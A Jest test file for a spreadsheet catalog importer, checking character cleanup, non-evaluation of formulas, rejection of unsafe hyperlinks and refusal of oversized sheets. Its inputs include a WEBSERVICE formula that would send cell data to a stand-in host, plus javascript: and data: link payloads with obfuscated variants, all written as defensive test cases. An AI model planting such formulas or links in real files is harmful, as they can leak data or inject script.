/** Cell texts that Excel can hold and a database or a page cannot, and lists without an end. */
import JSZip from 'jszip';
import { describe, expect, it } from '@jest/globals';
import { readCatalogWorkbook } from '../src/import';
import { catalogWorkbook, type CatalogSheetModel } from './fixtures/catalog';

const MODEL: CatalogSheetModel = { code: 'ACU**X', app: { Cool: 'O' }, remote: { Cool: 'O' } };
const read = async (model: Partial<CatalogSheetModel>, sheetName?: string) =>
  readCatalogWorkbook(
    await catalogWorkbook({ models: [{ ...MODEL, ...model }], ...(sheetName && { sheetName }) }),
    'models.xlsx',
  );
/** Every character is whole and no cell shows less than it holds. */
const isStorable = (value: unknown) => !/\\u0000|\\ud[89a-f]/i.test(JSON.stringify(value));

describe('text of a cell', () => {
  it('loses control characters and half characters, as Excel writes them', async () => {
    const { models, warnings } = await read({
      remark: 'Wall_x0000_ type_xD800_',
      gen: 'Gen_x0001_ 4',
      app: { Cool: '_x0000_O', Dry: 'later_xDC00__x0000_' },
    });
    expect(models[0]!.fields).toMatchObject({ remark: 'Wall type', gen: 'Gen 4' });
    expect(models[0]!.cells[0]).toMatchObject({ controlPath: 'app', value: 'read_write' });
    expect(warnings).toMatchObject([{ kind: 'mark_unreadable', name: 'Dry', text: 'later' }]);
  });

  it('is quoted without half a character at the end', async () => {
    const { warnings } = await read({
      app: { Cool: `${'x'.repeat(199)}\u{1f600}${'y'.repeat(30_000)}` },
    });
    expect(warnings).toMatchObject([{ kind: 'mark_unreadable', text: 'x'.repeat(199) }]);
    expect(isStorable(warnings)).toBe(true);
  });

  it('keeps tabs and line ends of a remark', async () => {
    const { models } = await read({ remark: 'Wall type\nWhite' });
    expect(models[0]!.fields.remark).toBe('Wall type\nWhite');
  });

  it('is never run: a formula counts with the result that Excel saved', async () => {
    const { models } = await read({
      sw: { formula: 'WEBSERVICE("https://a.example/"&B4)', result: 'SW-4120' },
      remark: '=HYPERLINK("https://a.example")',
    });
    expect(models[0]).toMatchObject({
      ids: { swIndoor: 'SW-4120' },
      fields: { remark: '=HYPERLINK("https://a.example")', manualUrl: '' },
    });
  });
});

describe('a link', () => {
  const linkTo = async (target: string) => {
    const content = await catalogWorkbook({
      models: [
        { ...MODEL, app: { Cool: { text: 'Manual', hyperlink: 'https://a.example/LINK' } } },
      ],
    });
    const zip = await JSZip.loadAsync(content);
    const part = 'xl/worksheets/_rels/sheet1.xml.rels';
    const rels = await zip.file(part)!.async('string');
    zip.file(part, rels.replace('https://a.example/LINK', target));
    return readCatalogWorkbook(await zip.generateAsync({ type: 'nodebuffer' }), 'models.xlsx');
  };

  it.each([
    'javascript:alert(1)',
    '&#106;avascript:alert(1)',
    ' java&#9;script:alert(1)',
    'data:text/html,x',
    'https:a.example',
    'https://',
  ])('that no page may open is told and not taken: %s', async (target) => {
    const { models, warnings } = await linkTo(target);
    expect(models[0]!.fields).not.toHaveProperty('manualUrl');
    expect(warnings).toMatchObject([{ kind: 'field_unreadable', field: 'manualUrl' }]);
  });

  it('is read as the file means it', async () => {
    const { models } = await linkTo('https://a.example/m?a=1&amp;b=2');
    expect(models[0]!.fields.manualUrl).toBe('https://a.example/m?a=1&b=2');
    // No XML file may have these; nothing of the file is read then.
    for (const character of ['&#0;', '&#xD800;', '&#x110000;']) {
      await expect(linkTo(`https://a.example/${character}`)).rejects.toMatchObject({
        code: 'CORRUPT_FILE',
      });
    }
  });
});

it('a sheet with more cells that cannot be read than a person can look at is refused', async () => {
  const names = Array.from({ length: 180 }, (_, i) => `F${i}`);
  const marks = Object.fromEntries(names.map((name) => [name, 'yes']));
  const models = Array.from({ length: 60 }, (_, i): CatalogSheetModel => ({
    code: `ACU${i}**X`,
    app: marks,
    remote: marks,
  }));
  const groups = [{ group: 'Mode', functions: names }];
  const content = await catalogWorkbook({ title: null, groups, models, mergeRows: false });
  await expect(readCatalogWorkbook(content, 'models.xlsx')).rejects.toMatchObject({
    code: 'FILE_TOO_LARGE',
  });
});
